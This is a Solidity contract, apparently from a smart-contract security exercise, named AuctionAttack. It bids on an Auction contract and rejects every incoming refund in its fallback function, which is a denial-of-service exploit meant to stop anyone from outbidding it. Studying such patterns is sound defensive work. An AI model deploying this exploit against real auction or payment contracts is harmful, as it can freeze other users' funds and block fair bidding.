pragma solidity ^0.8.13;



import "../../src/dos-2/Auction.sol";
contract AuctionAttack{
    Auction auction;

    constructor(address _auctionAddress) {
        auction = Auction(_auctionAddress);
    }

    fallback() external payable {
        revert("DoS Attack: Rejecting ETH");
    }
    function bid() external payable {
        auction.bid{value: msg.value}();
    }
}